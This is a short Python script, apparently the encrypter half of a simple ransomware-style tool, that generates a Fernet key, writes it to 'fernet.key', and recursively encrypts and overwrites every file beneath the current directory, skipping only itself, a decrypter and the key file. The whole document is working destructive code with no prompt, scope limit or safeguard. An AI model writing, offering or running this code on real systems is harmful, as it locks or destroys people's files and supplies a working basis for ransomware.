from cryptography.fernet import Fernet
from pathlib import Path
import os

key = Fernet.generate_key()
Path("fernet.key").write_bytes(key)
f = Fernet(key)
special = ["encrypter.py", "decrypter.py", "fernet.key"]


def encrypt(file):
    filep = Path(file)
    filep.write_bytes(f.encrypt(filep.read_bytes()))

def rec(curr_path):
    for thing in os.listdir(curr_path):
        if thing in special: continue
        
        curr_thing = curr_path + "/" + thing

        if os.path.isdir(curr_thing):
            rec(curr_thing)
        elif os.path.isfile(curr_thing):
            encrypt(curr_thing)


for thing in os.listdir():
    if thing in special: continue

    if os.path.isdir(thing):
        rec(thing)
    elif os.path.isfile(thing):
        encrypt(thing)
